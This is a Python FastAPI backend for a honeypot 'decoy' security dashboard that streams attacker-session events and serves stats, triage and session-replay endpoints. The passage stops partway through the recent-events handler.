"""
CI/CDecoy Dashboard — Backend
FastAPI + SSE (from NATS) + REST (from TimescaleDB)

Serves the Vite-built React SPA from static/.
React Router handles client-side routing — all non-API
paths fall through to index.html.

Tables used: decoy_events (hypertable), decoy_sessions, engage_outcomes
"""

import asyncio
import json
import logging
import os
import random
import re
import secrets
import time
import uuid
from collections import OrderedDict, defaultdict, deque
from collections.abc import AsyncGenerator
from contextlib import asynccontextmanager
from datetime import UTC, datetime, timedelta
from pathlib import Path

import asyncpg
import nats
from fastapi import Depends, FastAPI, HTTPException, Request, status
from fastapi.middleware.cors import CORSMiddleware
from fastapi.responses import FileResponse, HTMLResponse, JSONResponse, RedirectResponse
from fastapi.staticfiles import StaticFiles
from metrics import (
    API_REQUESTS,
    DB_QUERY_LATENCY,
    EVENT_BUFFER_SIZE,
    SSE_CONNECTIONS,
)
from prometheus_client import make_asgi_app
from sse_starlette.sse import EventSourceResponse

logger = logging.getLogger(__name__)

# ── Config ──────────────────────────────────────────
NATS_URL = os.getenv("NATS_URL", "nats://localhost:4222")
DB_DSN = os.getenv("DB_DSN", "postgresql://cicdecoy:cicdecoy@localhost:5432/cicdecoy?sslmode=prefer")
NATS_SUBJECTS = os.getenv("NATS_SUBJECTS", "cicdecoy.enriched.events.>")
STATIC_DIR = Path(__file__).parent / "static"


# ── Auth ────────────────────────────────────────────
#
# Simple shared-secret API-key auth. The dashboard is an internal SOC tool
# (single shared team-key — no multi-user concept); OIDC can layer on later.
#
# Header: X-API-Key: <key>
# Query:  ?api_key=<key>     (only used for SSE; EventSource cannot set headers)
#
# Public endpoints (no key required):
#   - /healthz  (k8s liveness)
#   - /metrics  (Prometheus scrape)
#   - /         + /assets/*  + /static/*   (static SPA assets)
#
# In dev (no KUBERNETES_SERVICE_HOST, DASHBOARD_REQUIRE_AUTH!=true, and no key
# configured) an ephemeral key is generated and logged loudly. In prod-looking
# environments (k8s OR DASHBOARD_REQUIRE_AUTH=true) with no key, the app
# refuses to start.

API_KEY_HEADER = "X-API-Key"
API_KEY_QUERY = "api_key"


def _looks_like_production() -> bool:
    if os.getenv("DASHBOARD_REQUIRE_AUTH", "").lower() == "true":
        return True
    if os.getenv("KUBERNETES_SERVICE_HOST"):
        return True
    return False


def _resolve_api_key() -> str:
    """
    Resolve the API key at startup.

    - If DASHBOARD_API_KEY is set, use it.
    - Else if production-looking, exit with a clear error.
    - Else (dev), generate an ephemeral key and log it loudly.
    """
    key = os.getenv("DASHBOARD_API_KEY", "").strip()
    if key:
        if len(key) < 16:
            print(
                "[auth] WARNING — DASHBOARD_API_KEY is shorter than 16 characters. "
                "Use a strong random key (32+ chars recommended).",
                flush=True,
            )
        return key

    if _looks_like_production():
        print(
            "[auth] FATAL — DASHBOARD_API_KEY is required in production "
            "(KUBERNETES_SERVICE_HOST set or DASHBOARD_REQUIRE_AUTH=true). "
            "Refusing to start.",
            flush=True,
        )
        raise SystemExit(1)

    # Dev mode — generate ephemeral key and log loudly.
    ephemeral = secrets.token_urlsafe(32)
    banner = "=" * 72
    print(banner, flush=True)
    print(
        f"[auth] WARNING  No API key set; generated ephemeral key: {ephemeral}",
        flush=True,
    )
    print(
        "[auth]          Set DASHBOARD_API_KEY for production or persistent dev use.",
        flush=True,
    )
    print(banner, flush=True)
    return ephemeral


API_KEY = _resolve_api_key()


def _extract_key(request: Request) -> str | None:
    """Pull the API key from header or query-string."""
    header_key = request.headers.get(API_KEY_HEADER)
    if header_key:
        return header_key
    return request.query_params.get(API_KEY_QUERY)


class RateLimiter:
    """Simple in-memory sliding window rate limiter."""

    def __init__(self, max_requests: int = 100, window_seconds: int = 60):
        self._max = max_requests
        self._window = window_seconds
        self._requests: dict[str, list[float]] = defaultdict(list)

    def check(self, key: str) -> bool:
        now = time.monotonic()
        timestamps = self._requests[key]
        # Remove expired
        active = [t for t in timestamps if now - t < self._window]
        if not active:
            # Clean up expired key entirely to prevent unbounded dict growth
            self._requests.pop(key, None)
            self._requests[key] = [now]
            return True
        if len(active) >= self._max:
            self._requests[key] = active
            return False
        active.append(now)
        self._requests[key] = active
        return True


_rate_limiter = RateLimiter()


async def require_api_key(request: Request) -> None:
    """
    FastAPI dependency: reject requests without a valid key.

    Accepts `X-API-Key` header OR `?api_key=` query param (SSE needs the
    query variant because browser EventSource can't set headers).

    Uses secrets.compare_digest for constant-time comparison.
    Enforces per-key rate limiting (100 requests / 60 seconds).
    """
    provided = _extract_key(request)

    # Rate-limit BEFORE auth check to prevent brute-force attacks on the
    # API key.  Use the provided key (or client IP) as the limiter key so
    # that failed attempts still consume tokens.
    limiter_key = provided or (request.client.host if request.client else "unknown")
    if not _rate_limiter.check(limiter_key):
        raise HTTPException(
            status_code=status.HTTP_429_TOO_MANY_REQUESTS,
            detail="Rate limit exceeded — try again later",
        )

    if not provided or not secrets.compare_digest(provided, API_KEY):
        raise HTTPException(
            status_code=status.HTTP_401_UNAUTHORIZED,
            detail="Missing or invalid API key",
            headers={"WWW-Authenticate": "ApiKey"},
        )


# ── Global state ────────────────────────────────────
nc = None
db_pool = None
MAX_BUFFER = 500
event_buffer: deque[dict] = deque(maxlen=MAX_BUFFER)
subscribers: set[asyncio.Queue] = set()
_subscribers_lock = asyncio.Lock()
MAX_SESSION_CACHE = 10_000
session_cache: "OrderedDict[str, dict]" = OrderedDict()  # session_id -> {source_ip, username}
_cache_lock = asyncio.Lock()


async def _cache_session(sid: str, data: dict) -> dict:
    """Insert or update session in bounded LRU cache."""
    async with _cache_lock:
        if sid in session_cache:
            session_cache.move_to_end(sid)
            session_cache[sid].update(data)
            return session_cache[sid]
        session_cache[sid] = data
        session_cache.move_to_end(sid)
        while len(session_cache) > MAX_SESSION_CACHE:
            session_cache.popitem(last=False)  # evict oldest
        return session_cache[sid]


# ── Helpers ─────────────────────────────────────────

# SQL fragment to exclude non-routable / internal IPs (RFC1918, loopback, link-local).
_RFC1918_CIDRS = "'127.0.0.0/8','10.0.0.0/8','172.16.0.0/12','192.168.0.0/16','::1/128','fe80::/10'"


def _routable_ip_filter(col: str = "source_ip") -> str:
    """Return a SQL predicate that excludes non-routable IPs for the given column."""
    return f"NOT {col}::inet <<= ANY(ARRAY[{_RFC1918_CIDRS}]::inet[])"


def _parse_raw(val):
    """Handle raw_data being either dict or JSON string."""
    if val is None:
        return {}
    if isinstance(val, dict):
        return val
    try:
        return json.loads(val)
    except (json.JSONDecodeError, TypeError):
        return {}


def _parse_dict(val):
    """Safely parse a value that might be dict, JSON string, or None."""
    if val is None:
        return {}
    if isinstance(val, dict):
        return val
    if isinstance(val, str):
        try:
            return json.loads(val)
        except (json.JSONDecodeError, TypeError):
            return {}
    return {}


def _json_field(val):
    """Parse a JSONB field that might be string or already-parsed."""
    if val is None:
        return []
    if isinstance(val, list | dict):
        return val
    try:
        return json.loads(val)
    except (json.JSONDecodeError, TypeError):
        return []


# ── NATS handler ────────────────────────────────────
MAX_MESSAGE_SIZE = 1_048_576  # 1 MB
_oversized_messages = 0
_oversized_lock = asyncio.Lock()


async def nats_handler(msg):
    global _oversized_messages
    # ACK the message as soon as we receive it — the dashboard is a
    # live-view consumer; retrying stale events is worse than dropping.
    if hasattr(msg, "ack"):
        try:
            await msg.ack()
        except Exception:
            pass
    if len(msg.data) > MAX_MESSAGE_SIZE:
        async with _oversized_lock:
            _oversized_messages += 1
        logger.warning(
            f"Truncating oversized NATS message: {len(msg.data)} bytes (total truncated: {_oversized_messages})"
        )
    try:
        payload = json.loads(msg.data.decode())
        # Truncate large data fields to prevent memory issues
        for field in ("raw_data", "data"):
            if field in payload and isinstance(payload[field], str) and len(payload[field]) > 10000:
                payload[field] = payload[field][:10000] + "...[truncated]"
    except RecursionError:
        logger.warning("Rejected deeply nested JSON message (potential DoS)")
        return
    except (json.JSONDecodeError, UnicodeDecodeError):
        payload = {"raw": msg.data.decode(errors="replace")}

    data = _parse_dict(payload.get("data"))
    raw = _parse_dict(payload.get("raw_data"))

    resolved_ip = (
        payload.get("source_ip")
        or payload.get("client_ip")
        or payload.get("src_ip")
        or data.get("client_ip")
        or data.get("source_ip")
        or data.get("src_ip")
        or data.get("ip")
        or raw.get("client_ip")
        or raw.get("source_ip")
        or raw.get("src_ip")
        or raw.get("ip")
    )

    resolved_user = (
        payload.get("username")
        or payload.get("user")
        or data.get("username")
        or data.get("user")
        or raw.get("username")
        or raw.get("user")
    )

    sid = payload.get("session_id")
    if sid:
        etype = payload.get("event_type", "")
        if etype in ("connection.new", "auth.success", "session.start"):
            if resolved_ip or resolved_user:
                update = {}
                if resolved_ip:
                    update["source_ip"] = resolved_ip
                if resolved_user:
                    update["username"] = resolved_user
                await _cache_session(sid, update)

        async with _cache_lock:
            cached = session_cache.get(sid)
            cached_ip = cached.get("source_ip") if cached else None
            cached_user = cached.get("username") if cached else None
            if cached_ip or cached_user:
                if not resolved_ip and cached_ip:
                    resolved_ip = cached_ip
                if not resolved_user and cached_user:
                    resolved_user = cached_user

    if resolved_ip:
        payload["source_ip"] = resolved_ip
    if resolved_user:
        payload["username"] = resolved_user

    event = {
        "subject": msg.subject,
        "ts": datetime.now(UTC).isoformat(),
        "payload": payload,
    }

    event_buffer.append(event)
    EVENT_BUFFER_SIZE.set(len(event_buffer))

    dead = []
    async with _subscribers_lock:
        for q in list(subscribers):
            try:
                q.put_nowait(event)
            except asyncio.QueueFull:
                dead.append(q)
        for q in dead:
            subscribers.discard(q)


# ── Lifecycle ───────────────────────────────────────
@asynccontextmanager
async def lifespan(app: FastAPI):
    global nc, db_pool

    try:
        db_pool = await asyncpg.create_pool(
            DB_DSN,
            min_size=5,
            max_size=25,
            timeout=10,
            command_timeout=30,  # prevent queries from blocking indefinitely
        )
        async with db_pool.acquire() as conn:
            v = await conn.fetchval("SELECT version()")
            print(f"[db] Connected — {v[:60]}")
    except Exception as e:
        print(f"[db] WARNING — running without DB: {e}")
        db_pool = None

    try:
        nc = await nats.connect(
            NATS_URL,
            reconnect_time_wait=2,
            max_reconnect_attempts=-1,  # Retry forever
        )
        # Use JetStream durable consumer for message durability —
        # events survive dashboard restarts and NATS reconnections.
        # The "dashboard-live" consumer is pre-created by nats-init
        # with deliver_policy=new (only future messages).
        try:
            js = nc.jetstream()
            await js.subscribe(
                NATS_SUBJECTS,
                durable="dashboard-live",
                stream="ENRICHED_EVENTS",
                cb=nats_handler,
            )
            print(f"[nats] JetStream durable subscription active: {NATS_SUBJECTS}")
            # Also subscribe to alert streams so SOC sees real-time alerts
            # (IOC correlations, session alerts, honeytoken alerts)
            try:
                await js.subscribe(
                    "cicdecoy.alert.>",
                    durable="dashboard-alerts",
                    stream="ALERTS",
                    cb=nats_handler,
                )
                print("[nats] JetStream alert subscription active: cicdecoy.alert.>")
            except Exception as alert_err:
                # Non-fatal — alerts just won't show in live feed
                logger.warning("Alert stream subscription failed: %s", alert_err)
                try:
                    await nc.subscribe("cicdecoy.alert.>", cb=nats_handler)
                    print("[nats] Plain alert subscription active: cicdecoy.alert.>")
                except Exception:
                    pass
        except Exception as js_err:
            # Fallback to plain NATS if JetStream is not available
            logger.warning("JetStream unavailable (%s), falling back to plain NATS", js_err)
            await nc.subscribe(NATS_SUBJECTS, cb=nats_handler)
            await nc.subscribe("cicdecoy.alert.>", cb=nats_handler)
            print(f"[nats] Plain subscription (non-durable): {NATS_SUBJECTS} + alerts")
    except Exception as e:
        print(f"[nats] WARNING — running without NATS: {e}")
        nc = None

    yield

    if nc and nc.is_connected:
        try:
            await nc.drain()
        except Exception:
            logger.warning("Failed to drain NATS connection on shutdown")
    if db_pool:
        await db_pool.close()


app = FastAPI(title="CI/CDecoy Dashboard", lifespan=lifespan)

app.add_middleware(
    CORSMiddleware,
    allow_origins=os.getenv("CORS_ORIGINS", "").split(",") if os.getenv("CORS_ORIGINS") else [],
    allow_methods=["GET", "POST", "PATCH"],
    allow_headers=["X-API-Key"],
)

# SECURITY: In production, restrict /metrics access via NetworkPolicy
# or a sidecar auth proxy. Prometheus metrics may expose operational details.
metrics_app = make_asgi_app()
app.mount("/metrics", metrics_app)


@app.middleware("http")
async def add_security_headers(request: Request, call_next):
    response = await call_next(request)
    response.headers["X-Content-Type-Options"] = "nosniff"
    response.headers["X-Frame-Options"] = "DENY"
    response.headers["Referrer-Policy"] = "strict-origin-when-cross-origin"
    response.headers["Permissions-Policy"] = "camera=(), microphone=(), geolocation=()"
    if os.getenv("DASHBOARD_HSTS"):
        response.headers["Strict-Transport-Security"] = "max-age=31536000; includeSubDomains"
    return response


@app.middleware("http")
async def track_requests(request, call_next):
    response = await call_next(request)
    # Don't track /metrics itself (would be circular) or static files
    path = request.url.path
    if not path.startswith("/metrics") and not path.startswith("/static"):
        # Normalize paths to avoid unbounded label cardinality from
        # dynamic segments (UUIDs, token names) which would OOM Prometheus.
        normalized = re.sub(
            r"/[0-9a-f]{8,}(-[0-9a-f]{4,}){0,4}",
            "/:id",
            path,
        )
        # Collapse other dynamic segments after known prefixes
        normalized = re.sub(
            r"(/api/(?:sessions|honeytokens|actors|iocs))/[^/]+",
            r"\1/:id",
            normalized,
        )
        API_REQUESTS.labels(endpoint=normalized, method=request.method).inc()
    return response


# ── Public: health check (no auth) ──────────────────
@app.get("/healthz")
async def healthz():
    """Liveness probe — always public (no auth)."""
    return {"status": "ok"}


# ── SSE: Live event stream ──────────────────────────
@app.get("/api/events/stream", dependencies=[Depends(require_api_key)])
async def event_stream(request: Request):
    q: asyncio.Queue = asyncio.Queue(maxsize=100)
    async with _subscribers_lock:
        subscribers.add(q)
    SSE_CONNECTIONS.inc()

    async def generate() -> AsyncGenerator[dict, None]:
        try:
            for ev in list(event_buffer)[-50:]:
                yield {"event": "decoy_event", "data": json.dumps(ev)}
            while True:
                if await request.is_disconnected():
                    break
                try:
                    ev = await asyncio.wait_for(q.get(), timeout=15.0)
                    yield {"event": "decoy_event", "data": json.dumps(ev)}
                except TimeoutError:
                    yield {"event": "ping", "data": "keepalive"}
        finally:
            async with _subscribers_lock:
                subscribers.discard(q)
            SSE_CONNECTIONS.dec()

    return EventSourceResponse(generate())


# ── REST: Quick Stats ───────────────────────────────
@app.get("/api/stats", dependencies=[Depends(require_api_key)])
async def get_stats():
    if not db_pool:
        return JSONResponse({"error": "DB not connected"}, status_code=503)

    _start = time.time()
    async with db_pool.acquire() as conn:
        s = await conn.fetchrow(f"""
            SELECT
                (SELECT COUNT(*) FROM decoy_events WHERE timestamp > NOW() - INTERVAL '24 hours') AS ev24,
                (SELECT COUNT(DISTINCT session_id) FROM decoy_events) AS total_sessions,
                (SELECT COUNT(DISTINCT session_id) FROM decoy_events
                 WHERE event_type = 'connection.new'
                   AND timestamp > NOW() - INTERVAL '1 hour'
                   AND session_id NOT IN (
                     SELECT session_id FROM decoy_events WHERE event_type = 'session.end'
                   )) AS active,
                (SELECT COUNT(DISTINCT source_ip) FROM decoy_events
                 WHERE source_ip IS NOT NULL AND {_routable_ip_filter()}) AS ips,
                (SELECT COUNT(*) FROM decoy_events
                 WHERE severity IN ('high','critical')
                   AND timestamp > NOW() - INTERVAL '24 hours') AS high24,
                (SELECT COUNT(*) FROM decoy_events
                 WHERE event_type = 'honeytoken.triggered') AS ht,
                (SELECT COUNT(*) FROM (
                    SELECT e.session_id
                    FROM decoy_events e,
                         jsonb_array_elements(e.mitre_techniques) AS t(tech)
                    WHERE {_routable_ip_filter("e.source_ip")}
                      AND e.timestamp > NOW() - INTERVAL '7 days'
                    GROUP BY e.session_id
                    HAVING COUNT(DISTINCT (t.tech->>'tactic')) >= 3
                ) kc_sub) AS kc
        """)

        # Triage status counts
        triage_rows = await conn.fetch("""
            SELECT status, COUNT(*) AS cnt
            FROM session_triage
            GROUP BY status
        """)
    DB_QUERY_LATENCY.labels(query="stats").observe(time.time() - _start)

    triage_counts = {r["status"]: r["cnt"] for r in triage_rows}
    triage_summary = {
        "new": triage_counts.get("new", 0),
        "in_progress": triage_counts.get("in_progress", 0),
        "reviewed": triage_counts.get("reviewed", 0),
        "escalated": triage_counts.get("escalated", 0),
    }

    return {
        "total_sessions": s["total_sessions"],
        "active_sessions": s["active"],
        "total_events": s["ev24"],
        "unique_ips": s["ips"],
        "high_sev_24h": s["high24"],
        "honeytokens_triggered": s["ht"],
        "kill_chains": s["kc"],
        "triage": triage_summary,
        "db_connected": True,
        "nats_connected": nc is not None and nc.is_connected,
    }


# ── REST: Sessions ──────────────────────────────────
VALID_TRIAGE_STATUSES = {"new", "in_progress", "reviewed", "escalated"}
MAX_SESSION_ID_LEN = 512  # Reject absurdly long session IDs
MAX_REQUEST_BODY = 65_536  # 64 KB — ample for triage JSON payloads


def _validate_session_id(session_id: str) -> None:
    """Raise 400 if session_id is unreasonably long or empty."""
    if not session_id or len(session_id) > MAX_SESSION_ID_LEN:
        raise HTTPException(
            status_code=400,
            detail=f"session_id must be 1-{MAX_SESSION_ID_LEN} characters",
        )


@app.get("/api/sessions", dependencies=[Depends(require_api_key)])
async def get_sessions(limit: int = 50, offset: int = 0, triage: str | None = None):
    limit = max(1, min(limit, 1000))
    offset = max(0, offset)
    if triage and triage not in VALID_TRIAGE_STATUSES:
        return JSONResponse(
            {"error": f"Invalid triage status '{triage}'. Valid values: {', '.join(sorted(VALID_TRIAGE_STATUSES))}"},
            status_code=400,
        )
    if not db_pool:
        return JSONResponse({"sessions": [], "error": "DB not connected"}, status_code=503)

    _start = time.time()
    async with db_pool.acquire() as conn:
        # Build optional triage filter clause and params.
        # Use parameterized queries to prevent SQL injection.
        if triage:
            if triage == "new":
                # "new" means either explicitly set to 'new' OR not present in
                # the triage table at all (default state).
                triage_join = "LEFT JOIN session_triage st ON st.session_id = e.session_id"
                triage_where = "AND (st.status IS NULL OR st.status = 'new')"
                triage_params = []
                param_offset = 0
            else:
                triage_join = "JOIN session_triage st ON st.session_id = e.session_id"
                triage_where = "AND st.status = $1"
                triage_params = [triage]
                param_offset = 1
        else:
            triage_join = ""
            triage_where = ""
            triage_params = []
            param_offset = 0

        total_row = await conn.fetchrow(
            f"""
            SELECT COUNT(DISTINCT e.session_id) AS total
            FROM decoy_events e
            {triage_join}
            WHERE e.session_id != '' AND e.session_id != 'system' AND e.session_id != 'pre-auth'
              AND (e.source_ip IS NULL OR {_routable_ip_filter("e.source_ip")})
              {triage_where}
        """,
            *triage_params,
        )
        total = total_row["total"] if total_row else 0

        rows = await conn.fetch(
            f"""
            SELECT
                e.session_id,
                MAX(e.decoy_name) AS decoy_name,
                MAX(e.decoy_tier) AS decoy_tier,
                COALESCE(
                    MAX(e.source_ip)::TEXT,
                    MAX(e.raw_data->>'client_ip'),
                    MAX(e.raw_data->>'source_ip')
                ) AS source_ip,
                COALESCE(
                    MAX(e.raw_data->>'username'),
                    MAX(e.raw_data->'data'->>'username'),
                    MAX(e.raw_data->>'user')
                ) AS auth_username,
                MIN(e.timestamp) AS start_time,
                MAX(e.timestamp) AS end_time,
                EXTRACT(EPOCH FROM MAX(e.timestamp) - MIN(e.timestamp))::INT AS duration_seconds,
                COUNT(*) FILTER (WHERE e.event_type LIKE 'command%') AS event_count,
                MAX(e.severity) AS max_severity
            FROM decoy_events e
            {triage_join}
            WHERE e.session_id != '' AND e.session_id != 'system' AND e.session_id != 'pre-auth'
              AND (e.source_ip IS NULL OR {_routable_ip_filter("e.source_ip")})
              {triage_where}
            GROUP BY e.session_id
            ORDER BY MAX(e.timestamp) DESC
            LIMIT ${param_offset + 1} OFFSET ${param_offset + 2}
        """,
            *triage_params,
            limit,
            offset,
        )
    DB_QUERY_LATENCY.labels(query="sessions").observe(time.time() - _start)

    # Batch-fetch MITRE techniques for all sessions in one query + one connection
    session_ids = [r["session_id"] for r in rows]
    techs_by_session: dict[str, list] = {sid: [] for sid in session_ids}
    techniques_error = False
    triage_by_session: dict[str, str] = {}
    if session_ids:
        try:
            async with db_pool.acquire() as conn:
                tech_rows = await conn.fetch(
                    """
                    SELECT DISTINCT session_id,
                           t->>'technique_id' AS tid,
                           t->>'technique_name' AS tname,
                           t->>'tactic' AS tactic
                    FROM decoy_events,
                         jsonb_array_elements(mitre_techniques) AS t
                    WHERE session_id = ANY($1)
                      AND jsonb_array_length(mitre_techniques) > 0
                """,
                    session_ids,
                )
                for t in tech_rows:
                    techs_by_session.setdefault(t["session_id"], []).append(
                        {"technique_id": t["tid"], "technique_name": t["tname"], "tactic": t["tactic"]}
                    )
        except Exception as e:
            logger.warning(f"Failed to batch-fetch MITRE techniques for sessions: {e}")
            techniques_error = True

        # Batch-fetch triage statuses
        try:
            async with db_pool.acquire() as conn:
                triage_rows = await conn.fetch(
                    "SELECT session_id, status FROM session_triage WHERE session_id = ANY($1)",
                    session_ids,
                )
                for tr in triage_rows:
                    triage_by_session[tr["session_id"]] = tr["status"]
        except Exception as e:
            logger.warning(f"Failed to batch-fetch triage statuses: {e}")

    sessions = []
    for r in rows:
        techs = techs_by_session.get(r["session_id"], [])
        tactics = list(set(t["tactic"] for t in techs if t.get("tactic")))

        sessions.append(
            {
                "session_id": r["session_id"],
                "decoy_name": r["decoy_name"],
                "decoy_tier": r["decoy_tier"],
                "source_ip": r["source_ip"],
                "start_time": r["start_time"].isoformat() if r["start_time"] else None,
                "end_time": r["end_time"].isoformat() if r["end_time"] else None,
                "duration_seconds": r["duration_seconds"],
                "auth_username": r["auth_username"],
                "command_count": r["event_count"],
                "max_severity": r["max_severity"],
                "mitre_techniques": techs,
                "attack_phases": tactics,
                "kill_chain_detected": len(tactics) >= 3,
                "triage_status": triage_by_session.get(r["session_id"], "new"),
            }
        )

    result = {
        "sessions": sessions,
        "offset": offset,
        "limit": limit,
        "total": total,
        "techniques_available": not techniques_error,
    }
    return result


# ── REST: Session Triage ──────────────────────────
@app.get("/api/sessions/{session_id}/triage", dependencies=[Depends(require_api_key)])
async def get_triage(session_id: str):
    """Return triage status for a session, defaulting to 'new' if unset."""
    _validate_session_id(session_id)
    if not db_pool:
        return JSONResponse({"error": "DB not connected"}, status_code=503)

    async with db_pool.acquire() as conn:
        row = await conn.fetchrow(
            "SELECT status, analyst, notes, updated_at FROM session_triage WHERE session_id = $1",
            session_id,
        )

    if row:
        return {
            "session_id": session_id,
            "status": row["status"],
            "analyst": row["analyst"],
            "notes": row["notes"],
            "updated_at": row["updated_at"].isoformat() if row["updated_at"] else None,
        }
    return {"session_id": session_id, "status": "new", "analyst": None, "notes": None, "updated_at": None}


@app.patch("/api/sessions/{session_id}/triage", dependencies=[Depends(require_api_key)])
async def update_triage(session_id: str, request: Request):
    """Upsert triage status for a session (SOC analyst workflow)."""
    _validate_session_id(session_id)
    if not db_pool:
        return JSONResponse({"error": "DB not connected"}, status_code=503)

    # Guard against oversized request bodies (DoS via huge JSON)
    content_length = request.headers.get("content-length")
    if content_length and int(content_length) > MAX_REQUEST_BODY:
        return JSONResponse({"error": "Request body too large"}, status_code=413)

    try:
        raw_body = await request.body()
        if len(raw_body) > MAX_REQUEST_BODY:
            return JSONResponse({"error": "Request body too large"}, status_code=413)
        body = json.loads(raw_body)
    except (json.JSONDecodeError, ValueError):
        return JSONResponse({"error": "Invalid JSON body"}, status_code=400)
    except Exception:
        return JSONResponse({"error": "Invalid JSON body"}, status_code=400)

    if not isinstance(body, dict):
        return JSONResponse({"error": "Request body must be a JSON object"}, status_code=400)

    triage_status = body.get("status")
    analyst = str(body.get("analyst", "") or "")[:256]  # Cap analyst name
    notes = str(body.get("notes", "") or "")[:4096]  # Cap notes to 4KB
    if not analyst:
        analyst = None
    if not notes:
        notes = None

    if triage_status is not None and triage_status not in VALID_TRIAGE_STATUSES:
        return JSONResponse(
            {"error": f"Invalid status '{triage_status}'. Valid values: {', '.join(sorted(VALID_TRIAGE_STATUSES))}"},
            status_code=400,
        )

    if triage_status is None and analyst is None and notes is None:
        return JSONResponse(
            {"error": "No fields to update. Provide at least one of: status, analyst, notes"}, status_code=400
        )

    async with db_pool.acquire() as conn:
        # Verify the session actually exists before creating a triage record
        exists = await conn.fetchval(
            "SELECT EXISTS(SELECT 1 FROM decoy_events WHERE session_id = $1 LIMIT 1)",
            session_id,
        )
        if not exists:
            raise HTTPException(status_code=404, detail="Session not found")

        await conn.execute(
            """
            INSERT INTO session_triage (session_id, status, analyst, notes, updated_at)
            VALUES ($1, COALESCE($2, 'new'), $3, $4, NOW())
            ON CONFLICT (session_id) DO UPDATE SET
                status     = COALESCE($2, session_triage.status),
                analyst    = COALESCE($3, session_triage.analyst),
                notes      = COALESCE($4, session_triage.notes),
                updated_at = NOW()
            """,
            session_id,
            triage_status,
            analyst,
            notes,
        )

        row = await conn.fetchrow(
            "SELECT status, analyst, notes, updated_at FROM session_triage WHERE session_id = $1",
            session_id,
        )

    return {
        "session_id": session_id,
        "status": row["status"],
        "analyst": row["analyst"],
        "notes": row["notes"],
        "updated_at": row["updated_at"].isoformat() if row["updated_at"] else None,
    }


# ── REST: Session drill-down (no command.response) ──
@app.get("/api/sessions/{session_id}/events", dependencies=[Depends(require_api_key)])
async def get_session_events(session_id: str, limit: int = 200, offset: int = 0):
    _validate_session_id(session_id)
    limit = max(1, min(limit, 1000))
    offset = max(0, offset)
    if not db_pool:
        return JSONResponse({"events": [], "error": "DB not connected"}, status_code=503)

    async with db_pool.acquire() as conn:
        total_row = await conn.fetchrow(
            """
            SELECT COUNT(*) AS total FROM decoy_events
            WHERE session_id = $1 AND event_type != 'command.response'
        """,
            session_id,
        )
        total = total_row["total"] if total_row else 0

        rows = await conn.fetch(
            """
            SELECT event_id, timestamp, event_type, severity,
                   source_ip::TEXT, source_port, raw_data,
                   mitre_techniques, tool_signatures, tags
            FROM decoy_events
            WHERE session_id = $1
              AND event_type != 'command.response'
            ORDER BY timestamp ASC
            LIMIT $2 OFFSET $3
        """,
            session_id,
            limit,
            offset,
        )

    return {
        "session_id": session_id,
        "events": [
            {
                "event_id": r["event_id"],
                "timestamp": r["timestamp"].isoformat(),
                "event_type": r["event_type"],
                "severity": r["severity"],
                "source_ip": r["source_ip"],
                "command": (_parse_raw(r["raw_data"])).get("command", (_parse_raw(r["raw_data"])).get("input", "")),
                "raw_data": _parse_raw(r["raw_data"]),
                "mitre_techniques": _json_field(r["mitre_techniques"]),
                "tool_signatures": _json_field(r["tool_signatures"]),
            }
            for r in rows
        ],
        "offset": offset,
        "limit": limit,
        "total": total,
    }


# ── REST: Session replay (includes command.response) ─
@app.get("/api/sessions/{session_id}/replay", dependencies=[Depends(require_api_key)])
async def get_session_replay(session_id: str):
    """Full session replay with command-response pairing and timing deltas."""
    _validate_session_id(session_id)
    if not db_pool:
        return JSONResponse({"events": [], "error": "DB not connected"}, status_code=503)

    async with db_pool.acquire() as conn:
        rows = await conn.fetch(
            """
            SELECT event_id, timestamp, event_type, severity,
                   source_ip::TEXT, source_port, raw_data,
                   mitre_techniques, tool_signatures, tags
            FROM decoy_events
            WHERE session_id = $1
            ORDER BY timestamp ASC, event_type ASC
        """,
            session_id,
        )

        summary_row = await conn.fetchrow(
            """
            SELECT
                MIN(timestamp) AS start_time,
                MAX(timestamp) AS end_time,
                EXTRACT(EPOCH FROM MAX(timestamp) - MIN(timestamp))::INT AS duration_seconds,
                COUNT(*) FILTER (WHERE event_type IN ('command.exec', 'command')) AS command_count,
                MAX(severity) AS max_severity,
                MAX(decoy_name) AS decoy_name,
                MAX(decoy_tier) AS decoy_tier,
                COALESCE(MAX(source_ip)::TEXT, MAX(raw_data->>'client_ip')) AS source_ip,
                COALESCE(MAX(raw_data->>'username'), MAX(raw_data->'data'->>'username')) AS username
            FROM decoy_events
            WHERE session_id = $1
        """,
            session_id,
        )

        tech_rows = await conn.fetch(
            """
            SELECT DISTINCT t->>'technique_id' AS tid,
                   t->>'technique_name' AS tname,
                   t->>'tactic' AS tactic
            FROM decoy_events,
                 jsonb_array_elements(mitre_techniques) AS t
            WHERE session_id = $1
              AND jsonb_array_length(mitre_techniques) > 0
        """,
            session_id,
        )

    events = []
    prev_ts = None
    for r in rows:
        raw = _parse_raw(r["raw_data"])
        ts = r["timestamp"]
        delta_ms = int((ts - prev_ts).total_seconds() * 1000) if prev_ts else None
        prev_ts = ts

        events.append(
            {
                "event_id": r["event_id"],
                "timestamp": ts.isoformat(),
                "event_type": r["event_type"],
                "severity": r["severity"],
                "source_ip": r["source_ip"],
                "command": raw.get("command", raw.get("input", "")),
                "response": raw.get("response", raw.get("output", "")),
                "raw_data": raw,
                "mitre_techniques": _json_field(r["mitre_techniques"]),
                "tool_signatures": _json_field(r["tool_signatures"]),
                "delta_ms": delta_ms,
            }
        )

    techs = [{"technique_id": t["tid"], "technique_name": t["tname"], "tactic": t["tactic"]} for t in tech_rows]
    tactics = list(set(t["tactic"] for t in techs if t.get("tactic")))

    summary = {}
    if summary_row:
        summary = {
            "start_time": summary_row["start_time"].isoformat() if summary_row["start_time"] else None,
            "end_time": summary_row["end_time"].isoformat() if summary_row["end_time"] else None,
            "duration_seconds": summary_row["duration_seconds"],
            "command_count": summary_row["command_count"],
            "max_severity": summary_row["max_severity"],
            "decoy_name": summary_row["decoy_name"],
            "decoy_tier": summary_row["decoy_tier"],
            "source_ip": summary_row["source_ip"],
            "username": summary_row["username"],
            "mitre_techniques": techs,
            "attack_phases": tactics,
            "kill_chain_detected": len(tactics) >= 3,
        }

    return {"session_id": session_id, "summary": summary, "events": events}


# ── REST: Recent events ────────────────────────────
@app.get("/api/events", dependencies=[Depends(require_api_key)])
async def get_events(limit: int = 100, offset: int = 0, severity: str | None = None):
    limit = max(1, min(limit, 1000))
    offset = max(0, offset)
    VALID_SEVERITIES = {"info", "low", "medium", "high", "critical"}
    if severity and severity not in VALID_SEVERITIES:
        return JSONResponse(
            {"error": f"Invalid severity '{severity}'. Valid values: {', '.join(sorted(VALID_SEVERITIES))}"},
            status_code=400,
        )
